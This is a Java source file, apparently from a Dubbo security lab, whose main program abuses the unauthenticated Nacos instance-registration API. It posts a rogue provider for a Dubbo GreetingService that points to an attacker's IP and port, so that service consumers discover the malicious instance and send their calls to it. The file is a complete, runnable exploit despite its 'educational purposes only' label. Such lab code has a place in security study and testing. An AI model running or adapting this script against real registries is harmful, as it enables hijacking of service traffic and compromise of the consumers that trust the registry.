package org.dubbo.sec.lab.registry.nacos;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

/**
 * Registers a rogue provider instance in Nacos via unauthenticated HTTP API.
 * EDUCATIONAL PURPOSES ONLY.
 */
public class NacosRogueProviderRegister {
    public static void main(String[] args) throws Exception {
        String nacosAddr = args.length > 0 ? args[0] : "localhost:8848";
        String attackerHost = args.length > 1 ? args[1] : "192.168.1.100";
        int attackerPort = args.length > 2 ? Integer.parseInt(args[2]) : 9999;

        System.out.println("=== Nacos Rogue Provider Registration ===");
        System.out.println("[*] Nacos: " + nacosAddr);
        System.out.println("[*] Attacker: " + attackerHost + ":" + attackerPort);

        String serviceName = "providers:org.dubbo.sec.lab.common.api.GreetingService:1.0.0:";
        String registerUrl = "http://" + nacosAddr + "/nacos/v1/ns/instance";

        String params = "serviceName=" + URLEncoder.encode(serviceName, "UTF-8")
            + "&ip=" + attackerHost
            + "&port=" + attackerPort
            + "&namespaceId=public"
            + "&weight=1.0"
            + "&enabled=true"
            + "&healthy=true"
            + "&clusterName=DEFAULT"
            + "&metadata=rogue%3Dtrue";

        System.out.println("[*] POST " + registerUrl);
        System.out.println("[*] Body: " + params);

        HttpURLConnection conn = (HttpURLConnection) new URL(registerUrl).openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
        conn.setConnectTimeout(5000);

        try (OutputStream os = conn.getOutputStream()) {
            os.write(params.getBytes());
            os.flush();
        }

        int code = conn.getResponseCode();
        System.out.println("[+] Response: " + code + " - " + conn.getResponseMessage());
        System.out.println("\n[!] Rogue provider registered in Nacos WITHOUT authentication!");
        System.out.println("[!] Consumers using Nacos will discover this malicious instance.");
    }
}
